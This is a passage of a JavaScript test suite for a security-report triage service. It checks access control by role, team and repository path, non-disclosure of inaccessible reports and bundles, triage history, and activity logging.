  assert.equal((await post(cookiePair(fx.frankSess.setCookie), fx.frankSess.csrfToken, { entries: { own: null } })).statusCode, 404)
  // Validation: bad body shape, malformed entry, over the entry-count cap.
  assert.equal((await post(bCk, fx.bobSess.csrfToken, { entries: [] })).statusCode, 400)
  assert.equal((await post(bCk, fx.bobSess.csrfToken, { entries: { own: { triage: 'wizard' } } })).statusCode, 400)
  const many = Object.fromEntries(Array.from({ length: 201 }, (_, i) => [`f${i}`, null]))
  assert.equal((await post(bCk, fx.bobSess.csrfToken, { entries: many })).statusCode, 400)
  // bob may not touch 'dep' — his permissions strip it from the report, so a
  // write to it 404s without revealing the finding exists (through a
  // groups-shaped dump of the same findings just the same)...
  assert.equal((await post(bCk, fx.bobSess.csrfToken, { entries: { dep: { color: 'red' } } })).statusCode, 404)
  const groupedId = randomUUID()
  await db.insertReport({ id: groupedId, filename: 'scan3.json', contentType: 'application/json', byteSize: 5, sha256: 'z', uploadedBy: fx.admin.id, uploadedByLogin: 'alice', repoId: 7, bundleId: null, bundleIntegrity: null, visible: true }, fx.now)
  await reportStore.put(groupedId, Buffer.from(JSON.stringify({ source: 'native', groups: [[{ id: 'own', file: 'src/a.js' }], [{ id: 'dep', file: 'node_modules/x/y.js' }]] })))
  assert.equal((await upload(`/api/reports/${groupedId}/triage`, bCk, fx.bobSess.csrfToken, JSON.stringify({ entries: { dep: { color: 'red' } } }))).statusCode, 404)
  assert.equal((await upload(`/api/reports/${groupedId}/triage`, bCk, fx.bobSess.csrfToken, JSON.stringify({ entries: { own: { color: 'red' } } }))).statusCode, 200)
  // ...while the admin (unrestricted) may annotate it — but not a finding the
  // report doesn't carry: the report is the scope, even for an admin.
  assert.equal((await post(cookiePair(fx.adminSess.setCookie), fx.adminSess.csrfToken, { entries: { dep: { color: 'gray' } } })).statusCode, 200)
  assert.equal((await post(cookiePair(fx.adminSess.setCookie), fx.adminSess.csrfToken, { entries: { elsewhere: { color: 'gray' } } })).statusCode, 404)

  // bob (triage role) writes two entries; flagged:false lands as false.
  assert.equal((await post(bCk, fx.bobSess.csrfToken, { entries: {
    own: { color: 'red', flagged: false },
    sec: { triage: 'fixed', fix: 'patched upstream' },
  } })).statusCode, 200)
  const bobView = async () => JSON.parse((await send('GET', T, bCk)).body).entries
  assert.deepEqual(await bobView(), {
    own: { color: 'red', flagged: false },
    sec: { triage: 'fixed', fix: 'patched upstream' },
  })
  // The write is attributed to bob.
  const [ownRow] = await db.listTriage([at(7, 'own')])
  assert.equal(ownRow.updatedByLogin, 'bob')

  // End-to-end read plane: carol (view role, dependencies-only) sees bob's
  // 'own' entry + the admin's 'dep' one; the security entry stays withheld.
  const carolEntries = JSON.parse((await send('GET', T, cookiePair(fx.carolSess.setCookie))).body).entries
  assert.deepEqual(carolEntries, { own: { color: 'red', flagged: false }, dep: { color: 'gray' } })

  // Whole-entry overwrite drops the fields the replacement doesn't carry.
  assert.equal((await post(bCk, fx.bobSess.csrfToken, { entries: { sec: { fix: 'still open' } } })).statusCode, 200)
  assert.deepEqual((await bobView()).sec, { fix: 'still open' })
  // null clears an entry — which reads back as null (the tombstone), so a
  // reader adopts the clear rather than mistaking it for never-set.
  assert.equal((await post(bCk, fx.bobSess.csrfToken, { entries: { own: null } })).statusCode, 200)
  assert.equal((await bobView()).own, null)

  // The trail behind it: GET …/triage/history?finding=<id> is gated like the
  // entries (401; 404 for a non-member; a stripped finding 404s; 400 without a
  // finding) and lists bob's writes on 'own' newest first, attributed to him.
  const H = (id, finding) => `/api/reports/${id}/triage/history${finding == null ? '' : `?finding=${encodeURIComponent(finding)}`}`
  assert.equal((await send('GET', H(fx.reportId, 'own'), null)).statusCode, 401)
  assert.equal((await send('GET', H(fx.reportId, 'own'), cookiePair(fx.erinSess.setCookie))).statusCode, 404)
  assert.equal((await send('GET', H(fx.reportId, 'dep'), bCk)).statusCode, 404)
  assert.equal((await send('GET', H(fx.reportId), bCk)).statusCode, 400)
  assert.equal((await send('POST', H(fx.reportId, 'own'), bCk)).statusCode, 405)
  const history = JSON.parse((await send('GET', H(fx.reportId, 'own'), bCk)).body)
  assert.equal(history.finding, 'own')
  assert.ok(history.events.every(e => e.actorId === fx.bobSess.userId && e.actorName === null))
  assert.deepEqual(history.events.map((e) => [e.actorLogin, e.entry]), [
    ['bob', null],
    ['bob', { color: 'red', flagged: false }],
    ['bob', { color: 'red' }], // the grouped-report write above
  ])
  assert.ok(history.events[0].seq > history.events[1].seq)
  // The admin's write on 'dep' is in dep's trail — readable by the admin, not bob.
  const depHistory = JSON.parse((await send('GET', H(fx.reportId, 'dep'), cookiePair(fx.adminSess.setCookie))).body)
  assert.deepEqual(depHistory.events.map((e) => [e.actorLogin, e.entry]), [['alice', { color: 'gray' }]])
  await db.close()
})

async function managerContentFixture(t) {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const reportStore = fakeBlobStore()
  const fx = await reportTriageFixture(db, reportStore)
  const team = (await db.listTeams()).find(row => row.name === 'Blue')
  await db.setTeamMember(team.id, fx.frankSess.userId, { dependencies: false, security: false })
  await db.removeTeamRepo(team.id, 7)
  await db.setTeamRepo(team.id, 7, 'src')
  await db.setReportRepo(fx.reportId, 7, 'src/app')
  const { send, upload } = bundleHarness(db, config, reportStore)
  const cookie = cookiePair(fx.frankSess.setCookie)
  const adminCookie = cookiePair(fx.adminSess.setCookie)
  const get = async path => JSON.parse((await send('GET', path, cookie)).body)
  const post = (path, body) => upload(`/api/admin/${path}`, cookie, fx.frankSess.csrfToken, JSON.stringify(body))
  return { ...fx, db, reportStore, team, cookie, adminCookie, get, post, send, upload }
}

test('managers manage unpublished reports only inside team repository paths, including reads, moves, triage and revocation', async (t) => {
  const f = await managerContentFixture(t)
  const { db, send, cookie, reportId, post, get } = f
  const template = (await db.listReports())[0]
  for (const [id, repoId, repoDirectory] of [['other', 8, 'src/app'], ['sibling', 7, 'src-other'], ['root', 7, ''], ['unassigned', null, '']]) {
    await db.insertReport({ ...template, id, repoId, repoDirectory, uploadedBy: f.admin.id }, f.now)
    await f.reportStore.put(id, Buffer.from('{}'))
    for (const path of [`/api/admin/reports/${id}`, `/api/reports/${id}`, `/api/reports/${id}/triage`]) assert.equal((await send('GET', path, cookie)).statusCode, 404, path)
    assert.equal((await post('reports/set-visible', { reportId: id, visible: true })).statusCode, 404)
    assert.equal((await post('reports/set-repo', { reportId: id, repoId: 7, directory: 'src' })).statusCode, 404)
    assert.equal((await send('DELETE', `/api/admin/reports/${id}`, cookie, f.frankSess.csrfToken)).statusCode, 404)
    assert.ok(await db.getReport(id), 'denied deletion keeps metadata')
    assert.ok(await f.reportStore.get(id), 'denied deletion keeps bytes')
  }
  await db.setReportVisible(reportId, false)
  const catalogue = await get('/api/admin/reports')
  assert.deepEqual(catalogue.reports.map(r => r.id), [reportId])
  assert.deepEqual(catalogue.repos, [{ repoId: 7, fullName: 'o/r' }])
  assert.deepEqual(catalogue.repoScopes, [{ repoId: 7, path: 'src' }])
  assert.ok((await get('/api/teams')).teams.some(team => team.reports.some(r => r.id === reportId)))
  for (const path of [`/api/admin/reports/${reportId}`, `/api/reports/${reportId}`, `/api/reports/${reportId}/triage`]) assert.equal((await send('GET', path, cookie)).statusCode, 200, path)
  assert.equal((await f.upload(`/api/reports/${reportId}/triage`, cookie, f.frankSess.csrfToken, JSON.stringify({ entries: { own: { color: 'blue' } } }))).statusCode, 200)
  assert.equal((await post('reports/set-visible', { reportId, visible: true })).statusCode, 200)
  for (const [repoId, directory] of [[8, 'src'], [7, ''], [7, 'src-other']]) assert.equal((await post('reports/set-repo', { reportId, repoId, directory })).statusCode, 403)
  assert.equal((await post('reports/set-repo', { reportId, repoId: 7, directory: 'src/new' })).statusCode, 200)
  const admin = JSON.parse((await send('GET', '/api/admin/reports', f.adminCookie)).body)
  assert.equal(admin.reports.length, 5, 'admin still has the entire catalogue')
  await db.removeTeamMember(f.team.id, f.frankSess.userId)
  assert.deepEqual((await get('/api/admin/reports')).reports, [])
  assert.equal((await send('GET', `/api/admin/reports/${reportId}`, cookie)).statusCode, 404)
  assert.equal((await post('reports/set-visible', { reportId, visible: false })).statusCode, 404)
})

test('manager uploads enforce embedded and explicit repository paths before storing content', async (t) => {
  const f = await managerContentFixture(t)
  const upload = (body, headers = {}) => f.upload('/api/admin/reports', f.cookie, f.frankSess.csrfToken, body, headers)
  const before = (await f.db.listReports()).length
  for (const headers of [{ 'x-repo-id': '8', 'x-repo-directory': 'src' }, { 'x-repo-id': '7' }, { 'x-repo-id': '7', 'x-repo-directory': 'src2' }]) {
    assert.equal((await upload('{"findings":[]}', headers)).statusCode, 403)
  }
  assert.equal((await upload(JSON.stringify({ repo: { github: 'o/other', directory: 'src' }, findings: [] }), { 'x-repo-id': '7', 'x-repo-directory': 'src' })).statusCode, 403, 'headers cannot override embedded private metadata')
  assert.equal((await upload(JSON.stringify({ repo: { github: 'o/r', directory: 'src/app' }, findings: [] }))).statusCode, 201)
  assert.equal((await upload('{"source":"explicit","findings":[]}', { 'x-repo-id': '7', 'x-repo-directory': 'src' })).statusCode, 201)
  assert.equal((await upload('{"findings":[]}')).statusCode, 201, 'managers can own unattached uploads')
  assert.equal((await f.db.listReports()).length, before + 3)
  await f.db.removeTeamMember(f.team.id, f.frankSess.userId)
  assert.equal((await upload('{"findings":[]}', { 'x-repo-id': '7', 'x-repo-directory': 'src' })).statusCode, 403)
})

test('manager bundle access, deduplication and report auto-linking respect team scopes', async (t) => {
  const f = await managerContentFixture(t)
  const uploadBundle = (bytes, repoId, admin = false) => f.upload('/api/admin/bundles', admin ? f.adminCookie : f.cookie, admin ? f.adminSess.csrfToken : f.frankSess.csrfToken, bytes, repoId == null ? {} : { 'x-repo-id': String(repoId), 'x-repo-directory': 'src' })
  const privateUpload = await uploadBundle('private bytes', 8, true)
  assert.equal(privateUpload.statusCode, 201)
  const privateBundle = JSON.parse(privateUpload.body)
  assert.equal((await uploadBundle('private bytes', 7)).statusCode, 409)
  const unattached = await uploadBundle('new bytes', null)
  assert.equal(unattached.statusCode, 201)
  assert.equal((await f.send('DELETE', `/api/admin/bundles/${JSON.parse(unattached.body).id}`, f.cookie, f.frankSess.csrfToken)).statusCode, 200)
  assert.equal((await uploadBundle('new bytes', 8)).statusCode, 403)
  assert.equal((await f.send('GET', `/api/admin/bundles/${privateBundle.id}`, f.cookie)).statusCode, 404)
  assert.equal((await f.send('DELETE', `/api/admin/bundles/${privateBundle.id}`, f.cookie, f.frankSess.csrfToken)).statusCode, 404)
  assert.equal((await f.post('bundles/set-repo', { bundleId: privateBundle.id, repoId: 7 })).statusCode, 404)
  const legacy = JSON.parse((await f.upload('/api/admin/reports', f.adminCookie, f.adminSess.csrfToken, JSON.stringify({ findings: [], bundleHashes: [privateBundle.integrity] }), { 'x-repo-id': '7', 'x-repo-directory': 'src' })).body)
  const safeList = (await f.get('/api/admin/reports')).reports.find(r => r.id === legacy.id)
  assert.equal(safeList.bundleId, null, 'legacy cross-scope links do not expose private bundle IDs or names')
  assert.equal(safeList.bundleFilename, null)
  const newReport = JSON.parse((await f.upload('/api/admin/reports', f.cookie, f.frankSess.csrfToken, JSON.stringify({ findings: [], bundleHashes: [privateBundle.integrity] }), { 'x-repo-id': '7', 'x-repo-directory': 'src' })).body)
  assert.equal(newReport.bundleId, null, 'new reports never resolve inaccessible bundle hashes')
  const futureHash = bundleIntegrity(Buffer.from('future bytes'))
  const template = (await f.db.listReports())[0]
  for (const [id, repoId, repoDirectory] of [['allowed-link', 7, 'src'], ['private-link', 8, 'src'], ['sibling-link', 7, 'elsewhere']]) {
    await f.db.insertReport({ ...template, id, repoId, repoDirectory, bundleId: null, bundleIntegrity: futureHash, uploadedBy: f.admin.id }, f.now)
  }
  const allowed = JSON.parse((await uploadBundle('future bytes', 7)).body)
  for (const row of (await f.db.listReports()).filter(r => r.id.endsWith('-link'))) assert.equal(row.bundleId, row.id === 'allowed-link' ? allowed.id : null)
  assert.deepEqual((await f.get('/api/admin/bundles')).bundles.map(b => b.id), [allowed.id])
  assert.equal((await f.send('GET', `/api/admin/bundles/${allowed.id}`, f.cookie)).statusCode, 200)
  assert.equal((await f.post('bundles/set-repo', { bundleId: allowed.id, repoId: 8 })).statusCode, 403)
  assert.equal((await f.post('bundles/set-repo', { bundleId: allowed.id, repoId: null })).statusCode, 200)
  assert.equal((await f.post('bundles/set-repo', { bundleId: allowed.id, repoId: 7, directory: 'src' })).statusCode, 200)
  await f.db.setReportRepo('sibling-link', 7, 'src/new')
  const beforeRepair = (await f.get('/api/teams')).teams.find(team => team.id === f.team.id)
  assert.equal((await uploadBundle('future bytes', 7)).statusCode, 200)
  assert.equal((await f.db.listReports()).find(r => r.id === 'sibling-link').bundleId, allowed.id, 'dedup reconciles reports that became accessible since the original upload')
  const afterRepair = (await f.get('/api/teams')).teams.find(team => team.id === f.team.id)
  assert.deepEqual(afterRepair.bundles, beforeRepair.bundles, 'dedup leaves the bundle catalog unchanged')
  for (const report of beforeRepair.reports) {
    const updated = afterRepair.reports.find(r => r.id === report.id)
    if (report.id === 'sibling-link') assert.notEqual(updated.cacheKey, report.cacheKey, 'repaired source links invalidate the report cache key')
    else assert.deepEqual(updated, report, 'unaffected reports keep their cache keys')
  }
  assert.equal((await f.send('DELETE', `/api/admin/bundles/${allowed.id}`, f.cookie, f.frankSess.csrfToken)).statusCode, 200)
  assert.ok(await f.db.getBundle(privateBundle.id))
})

test('a bundle\'s usage names the reports linked to it or declaring it, counting those the manager cannot read', async (t) => {
  const f = await managerContentFixture(t)
  const usage = async (id, cookie = f.cookie) => {
    const res = await f.send('GET', `/api/admin/bundles/${id}/usage`, cookie)
    return res.statusCode === 200 ? JSON.parse(res.body) : res.statusCode
  }
  const bundle = JSON.parse((await f.upload('/api/admin/bundles', f.adminCookie, f.adminSess.csrfToken, 'used bytes', { 'x-repo-id': '7', 'x-repo-directory': 'src' })).body)
  const other = JSON.parse((await f.upload('/api/admin/bundles', f.adminCookie, f.adminSess.csrfToken, 'other bytes', { 'x-repo-id': '7', 'x-repo-directory': 'src' })).body)
  const unused = JSON.parse((await f.upload('/api/admin/bundles', f.adminCookie, f.adminSess.csrfToken, 'unused bytes', { 'x-repo-id': '7', 'x-repo-directory': 'src' })).body)
  const privateBundle = JSON.parse((await f.upload('/api/admin/bundles', f.adminCookie, f.adminSess.csrfToken, 'private bytes', { 'x-repo-id': '8', 'x-repo-directory': 'src' })).body)
  const template = (await f.db.listReports())[0]
  for (const [id, repoId, bundleId, integrity, offset, uploadedBy = f.admin.id] of [
    ['linked', 7, bundle.id, bundle.integrity, 4], ['declared', 7, null, bundle.integrity, 3], ['private', 8, bundle.id, bundle.integrity, 2],
    ['own', 8, bundle.id, bundle.integrity, 1, f.frankSess.userId], ['elsewhere', 7, other.id, other.integrity, 0],
  ]) await f.db.insertReport({ ...template, id, filename: `${id}.json`, repoId, repoDirectory: 'src', bundleId, bundleIntegrity: integrity, uploadedBy }, f.now + offset)

  assert.deepEqual(await usage(bundle.id, f.adminCookie), { bundleId: bundle.id, otherReports: 0, reports: [
    { id: 'linked', filename: 'linked.json', linked: true }, { id: 'declared', filename: 'declared.json', linked: false }, { id: 'private', filename: 'private.json', linked: true },
    { id: 'own', filename: 'own.json', linked: true },
  ] }, 'newest first, a declared integrity without the link included')
  assert.deepEqual(await usage(bundle.id), { bundleId: bundle.id, otherReports: 1, reports: [
    { id: 'linked', filename: 'linked.json', linked: true }, { id: 'declared', filename: 'declared.json', linked: false }, { id: 'own', filename: 'own.json', linked: true },
  ] }, 'a report outside the manager\'s access is counted, not named; their own uploads they read anywhere')
  assert.deepEqual(await usage(unused.id), { bundleId: unused.id, reports: [], otherReports: 0 })
  assert.equal(await usage(privateBundle.id), 404, 'as the delete: only a bundle the manager can manage')
  assert.equal(await usage(randomUUID(), f.adminCookie), 404)
  assert.equal(await usage(bundle.id, cookiePair(f.carolSess.setCookie)), 403, 'viewers manage no bundles')
  assert.equal((await f.upload(`/api/admin/bundles/${bundle.id}/usage`, f.cookie, f.frankSess.csrfToken, '{}')).statusCode, 405)

  assert.equal((await f.send('DELETE', `/api/admin/bundles/${bundle.id}`, f.cookie, f.frankSess.csrfToken)).statusCode, 200)
  assert.equal(await usage(bundle.id, f.adminCookie), 404)
  assert.deepEqual((await f.db.listReportsForBundle(bundle.id, bundle.integrity)).map(r => [r.id, r.bundleId]), [['linked', null], ['declared', null], ['private', null], ['own', null]],
    'deleted, its reports keep the integrity a re-upload links again')
})

test('manager history includes scoped content changes and deletions, excludes repository and access administration, and rechecks grants', async (t) => {
  const f = await managerContentFixture(t)
  const history = (q = '') => f.get('/api/admin/history' + q)
  await f.db.recordActivity({ kind: 'repository', actor: 'alice', action: 'deactivated repository', repo: 'o/r' }, f.now)
  await f.db.recordActivity({ kind: 'access', actor: 'alice', action: 'changed team membership', repo: 'o/r' }, f.now)
  await f.post('reports/set-visible', { reportId: f.reportId, visible: false })
  const bundle = JSON.parse((await f.upload('/api/admin/bundles', f.cookie, f.frankSess.csrfToken, 'archive', { 'x-repo-id': '7', 'x-repo-directory': 'src' })).body)
  await f.db.recordActivity({ kind: 'repository', actor: 'alice', action: 'assigned from private/repository', bundleId: bundle.id, report: 'old-private-name.zip', repo: 'private/repository' }, f.now)
  assert.equal((await history('?kind=upload')).total, 2)
  assert.equal((await history('?kind=visibility')).total, 1)
  assert.equal((await history('?kind=access')).total, 0)
  const assignments = await history('?kind=repository')
  assert.equal(assignments.total, 1)
  assert.equal(assignments.history[0].report, 'bundle')
  assert.doesNotMatch(JSON.stringify(assignments), /private|deactivated/u)
  assert.equal((await history('?q=private')).total, 0)
  await f.db.setBundleRepo(bundle.id, 8)
  assert.equal((await history('?kind=repository')).total, 0, 'moving content out of scope also removes its history')
  await f.db.setBundleRepo(bundle.id, 7, 'src')
  assert.equal((await f.send('DELETE', `/api/admin/reports/${f.reportId}`, f.cookie, f.frankSess.csrfToken)).statusCode, 200)
  assert.equal((await f.send('DELETE', `/api/admin/bundles/${bundle.id}`, f.cookie, f.frankSess.csrfToken)).statusCode, 200)
  assert.equal((await history('?kind=delete&limit=1')).total, 2, 'deletion scopes survive the content row')
  await f.db.removeTeamRepo(f.team.id, 7)
  await f.db.setTeamRepo(f.team.id, 7, 'other-path')
  assert.equal((await history('?kind=delete')).total, 0, 'report and bundle deletions both require the original path grant')
  await f.db.removeTeamMember(f.team.id, f.frankSess.userId)
  assert.equal((await history()).total, 0)
  const admin = JSON.parse((await f.send('GET', '/api/admin/history', f.adminCookie)).body)
  assert.ok(admin.history.some(entry => entry.action === 'deactivated repository'))
  assert.ok(admin.history.some(entry => entry.action === 'changed team membership'))
  assert.ok(admin.history.some(entry => entry.report === 'old-private-name.zip'))
})

test('manager duplicate bundle races do not disclose an inaccessible winner', async (t) => {
  const f = await managerContentFixture(t)
  const insert = f.db.insertBundle.bind(f.db)
  t.mock.method(f.db, 'insertBundle', async (bundle, now) => {
    await insert({ ...bundle, id: 'private-winner', filename: 'secret-name.zip', repoId: 8, uploadedBy: f.admin.id }, now)
    await insert(bundle, now)
  })
  const res = await f.upload('/api/admin/bundles', f.cookie, f.frankSess.csrfToken, 'racing bytes', { 'x-repo-id': '7', 'x-repo-directory': 'src' })
  assert.equal(res.statusCode, 409)
  assert.deepEqual(JSON.parse(res.body), { error: 'bundle-conflict' })
  assert.deepEqual((await f.get('/api/admin/bundles')).bundles, [])
})

test('manager report reuse cannot disclose another team report, including a concurrent winner', async t => {
  const f = await managerContentFixture(t)
  const bytes = JSON.stringify({ findings: [{ id: 'private-finding' }] })
  await f.upload('/api/admin/reports', f.adminCookie, f.adminSess.csrfToken, bytes,
    { 'x-report-filename': 'private.json', 'x-repo-id': '8' })
  const before = f.reportStore.map.size
  const check = async body => {
    const res = await f.upload('/api/admin/reports', f.cookie, f.frankSess.csrfToken, body, { 'x-repo-id': '7', 'x-repo-directory': 'src' })
    assert.equal(res.statusCode, 409)
    assert.deepEqual(JSON.parse(res.body), { error: 'report-conflict' })
    assert.equal(f.reportStore.map.size, before)
  }
  await check(bytes)
  const insert = f.db.insertOrReuseReport.bind(f.db)
  t.mock.method(f.db, 'insertOrReuseReport', async (report, now) => {
    await insert({ ...report, id: 'private-winner', filename: 'secret.json', repoId: 8, uploadedBy: f.admin.id }, now)
    return insert(report, now)
  })
  await check(bytes + ' ')
})

test('Users Last Activity reflects successful authenticated changes, not reads, rejected requests or no-ops', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const reportStore = fakeBlobStore()
  const f = await reportTriageFixture(db, reportStore)
  const { send, upload } = bundleHarness(db, config, reportStore)
  const cookie = cookiePair(f.adminSess.setCookie)
  const csrf = f.adminSess.csrfToken
  let now = f.now + 10_000
  t.mock.method(Date, 'now', () => now)
  const users = async () => {
    const res = await send('GET', '/api/admin/users', cookie)
    assert.equal(res.statusCode, 200)
    return JSON.parse(res.body).users
  }
  const activityAt = async () => (await users()).find(user => user.id === f.admin.id).lastActivityAt
  const post = (path, body, token = csrf) => upload(`/api/admin/${path}`, cookie, token, JSON.stringify(body))
  assert.equal(await activityAt(), f.now, 'an authenticated read does not add activity')
  assert.equal((await post('reports/set-visible', { reportId: f.reportId, visible: false }, null)).statusCode, 403)
  assert.equal((await post('reports/set-visible', { reportId: 'missing', visible: false })).statusCode, 404)
  assert.equal((await post('reports/set-visible', { reportId: f.reportId, visible: true })).statusCode, 200)
  assert.equal(await activityAt(), f.now, 'rejected and unchanged mutations add no activity')
  assert.equal((await post('reports/set-visible', { reportId: f.reportId, visible: false })).statusCode, 200)
  assert.equal(await activityAt(), now)
  now += 1000
  assert.equal((await post('set-role', { userId: f.bobSess.userId, role: 'view' })).statusCode, 200)
  assert.equal(await activityAt(), now)
  assert.equal((await users()).find(user => user.id === f.bobSess.userId).lastActivityAt, null, 'the admin gets activity, not the edited account')
  now += 1000
  assert.equal((await post('teams', { name: 'New team' })).statusCode, 201)
  assert.equal(await activityAt(), now)
  now += 1000
  assert.equal((await upload('/api/admin/reports', cookie, csrf, '{}')).statusCode, 400)
  assert.equal(await activityAt(), now - 1000, 'rejected report content adds no activity')
  assert.equal((await upload('/api/admin/reports', cookie, csrf, '{"findings":[]}')).statusCode, 201)
  assert.equal(await activityAt(), now)
  now += 1000
  assert.equal((await upload('/api/admin/bundles', cookie, csrf, 'archive')).statusCode, 201)
  assert.equal(await activityAt(), now)
  const lastUpload = now
  now += 1000
  assert.equal((await upload('/api/admin/bundles', cookie, csrf, 'archive')).statusCode, 200)
  assert.equal(await activityAt(), lastUpload, 'a deduplicated upload creates no activity')
})
async function reportAccessFixture(t) {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const sessions = {}
  for (const [index, role] of ['admin', 'manage', 'manage', 'view'].entries()) {
    const session = await createSession(config, db, { githubUserId: index + 1, login: `access${index}`, name: null, avatarUrl: null }, Date.now())
    await db.setUserRole(session.userId, role)
    sessions[['admin', 'owner', 'manager', 'viewer'][index]] = session
  }
  for (const repoId of [1, 2]) await db.selectRepo({ repoId, fullName: `org/repo${repoId}`, private: true, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: sessions.admin.userId }, Date.now())
  const team = randomUUID()
  await db.createTeam(team, 'Scoped team', Date.now())
  await db.setTeamRepo(team, 1, 'packages/app')
  for (const who of ['manager', 'viewer']) await db.setTeamMember(team, sessions[who].userId, { dependencies: true, security: true })
  const store = fakeBlobStore()
  const harness = bundleHarness(db, config, store)
  async function seed({ owner = 'admin', repoId = 1, directory = 'packages/app', visible = true } = {}) {
    const id = randomUUID(), text = JSON.stringify({ findings: [{ id: 'shared-finding', title: 'Private finding', description: 'Report content', severity: 'high' }] })
    await db.insertReport({ id, filename: `${id}.json`, contentType: 'application/json', byteSize: text.length, sha256: id, uploadedBy: sessions[owner].userId, uploadedByLogin: owner, repoId, repoDirectory: directory, visible }, Date.now())
    await store.put(id, Buffer.from(text))
    return id
  }
  function get(path, who = 'manager') { return harness.send('GET', path, cookiePair(sessions[who].setCookie)) }
  function post(path, body, who = 'manager') { return harness.upload(path, cookiePair(sessions[who].setCookie), sessions[who].csrfToken, JSON.stringify(body)) }
  return { db, sessions, store, harness, team, seed, get, post }
}

test('manager report lists, previews, downloads and triage reads share ownership/team path access', async t => {
  const h = await reportAccessFixture(t)
  const own = await h.seed({ owner: 'manager', repoId: null, visible: false })
  const ownedElsewhere = await h.seed({ owner: 'manager', repoId: 2, visible: false })
  const scoped = await h.seed({ directory: 'packages/app/src' })
  const draft = await h.seed({ visible: false })
  const unrelated = await h.seed({ directory: 'packages/application' })
  const list = JSON.parse((await h.get('/api/admin/reports')).body).reports
  assert.deepEqual(new Set(list.map(r => r.id)), new Set([own, ownedElsewhere, scoped, draft]))
  assert.equal(list.find(r => r.id === ownedElsewhere).canChangeRepo, false)
  assert.equal(JSON.parse((await h.get('/api/admin/reports', 'admin')).body).reports.length, 5)
  for (const id of [own, ownedElsewhere, scoped, draft]) {
    for (const path of [`/api/reports/${id}`, `/api/admin/reports/${id}`, `/api/reports/${id}/triage`]) assert.equal((await h.get(path)).statusCode, 200, path)
  }
  for (const path of [`/api/reports/${unrelated}`, `/api/admin/reports/${unrelated}`, `/api/reports/${unrelated}/triage`, `/api/reports/${unrelated}/triage/history?finding=shared-finding`]) assert.equal((await h.get(path)).statusCode, 404, path)
  assert.equal((await h.get(`/api/reports/${draft}`, 'viewer')).statusCode, 403, 'drafts remain hidden from viewers')
  assert.equal((await h.get(`/api/reports/${scoped}`, 'viewer')).statusCode, 403)
  await h.db.removeTeamMember(h.team, h.sessions.manager.userId)
  assert.equal((await h.get(`/api/reports/${scoped}/triage`)).statusCode, 404, 'warm triage cache cannot bypass revoked membership')
  assert.equal((await h.get(`/api/reports/${own}`)).statusCode, 200)
  await h.db.setUserRole(h.sessions.manager.userId, 'view')
  assert.equal((await h.get(`/api/reports/${own}`)).statusCode, 403, 'ownership alone does not grant a viewer access')
})

test('report mutations cannot bypass scoped access or remove an inaccessible repository link', async t => {
  const h = await reportAccessFixture(t)
  const unrelated = await h.seed({ repoId: 2 })
  const own = await h.seed({ owner: 'manager', repoId: 2 })
  const scoped = await h.seed()
  const del = id => h.harness.send('DELETE', `/api/admin/reports/${id}`, cookiePair(h.sessions.manager.setCookie), h.sessions.manager.csrfToken)
  for (const id of [unrelated, own]) {
    const status = id === own ? 403 : 404
    assert.equal((await h.post('/api/admin/reports/set-visible', { reportId: id, visible: false })).statusCode, status)
    assert.equal((await h.post('/api/admin/reports/set-repo', { reportId: id, repoId: null })).statusCode, status)
    assert.equal((await del(id)).statusCode, status)
    assert.ok(await h.db.getReport(id))
  }
  assert.equal((await h.post('/api/admin/reports/set-repo', { reportId: scoped, repoId: 1, directory: 'packages/elsewhere' })).statusCode, 403)
  assert.equal((await h.post('/api/admin/reports/set-repo', { reportId: scoped, repoId: 1, directory: 'packages/app/subdir' })).statusCode, 200)
  assert.equal((await h.post('/api/admin/reports/set-visible', { reportId: scoped, visible: false })).statusCode, 200)
  assert.equal((await del(scoped)).statusCode, 200)
  const unattached = await h.seed({ owner: 'manager', repoId: null })
  assert.equal((await del(unattached)).statusCode, 200)
  const upload = directory => h.harness.upload('/api/admin/reports', cookiePair(h.sessions.manager.setCookie), h.sessions.manager.csrfToken, '{"findings":[]}', { 'x-repo-id': '1', 'x-repo-directory': directory })
  assert.equal((await upload('packages/app')).statusCode, 201)
  assert.equal((await upload('packages/application')).statusCode, 403)
})

test('No access overrides report/bundle ownership and teams for every managed data route', async t => {
  const h = await reportAccessFixture(t)
  const id = await h.seed({ owner: 'manager' })
  const bundle = randomUUID()
  await h.db.insertBundle({ id: bundle, integrity: 'private-integrity', filename: 'private.map', kind: 'sourcemap', byteSize: 2, uploadedBy: h.sessions.manager.userId, repoId: 1 }, Date.now())
  await h.db.setUserRole(h.sessions.manager.userId, 'none')
  const reads = [
    '/api/teams', `/api/avatar/${h.sessions.admin.userId}`, '/api/admin/reports', '/api/admin/bundles',
    '/api/admin/users', '/api/admin/teams', '/api/admin/repositories', '/api/admin/scan/models',
    `/api/reports/${id}`, `/api/admin/reports/${id}`, `/api/reports/${id}/triage`, `/api/reports/${id}/triage/history?finding=shared-finding`,
    `/api/bundles/${bundle}/metadata`, `/api/bundles/${bundle}/contents`, `/api/bundles/${bundle}/download`, `/api/admin/bundles/${bundle}`,
  ]
  let bodyReads = 0
  h.store.get = () => { bodyReads++; throw new Error('Blocked accounts must not read data') }
  for (const path of reads) {
    const res = await h.get(path)
    assert.equal(res.statusCode, 403, path)
    assert.deepEqual(JSON.parse(res.body), { error: 'forbidden' })
  }
  for (const path of ['/api/admin/reports', '/api/admin/bundles', '/api/admin/reports/set-visible', '/api/admin/reports/set-repo', '/api/admin/bundles/set-repo', `/api/reports/${id}/triage`]) assert.equal((await h.post(path, { reportId: id, bundleId: bundle, repoId: null, visible: false })).statusCode, 403, path)
  for (const path of [`/api/admin/reports/${id}`, `/api/admin/bundles/${bundle}`]) assert.equal((await h.harness.send('DELETE', path, cookiePair(h.sessions.manager.setCookie), h.sessions.manager.csrfToken)).statusCode, 403)
  assert.equal(bodyReads, 0)
  assert.ok(await h.db.getReport(id)); assert.ok(await h.db.getBundle(bundle))
  assert.equal((await h.get('/api/auth/session')).statusCode, 200, 'blocked users can see their own role')
  assert.equal((await h.post('/api/auth/logout', {})).statusCode, 204, 'blocked users can sign out')
})

for (const suffix of ['', '/triage']) {
  test(`report access revoked during blob loading is denied (${suffix || 'body'})`, async t => {
    const h = await reportAccessFixture(t), id = await h.seed()
    const original = h.store.get
    h.store.get = async key => { await h.db.setUserRole(h.sessions.manager.userId, 'none'); return original(key) }
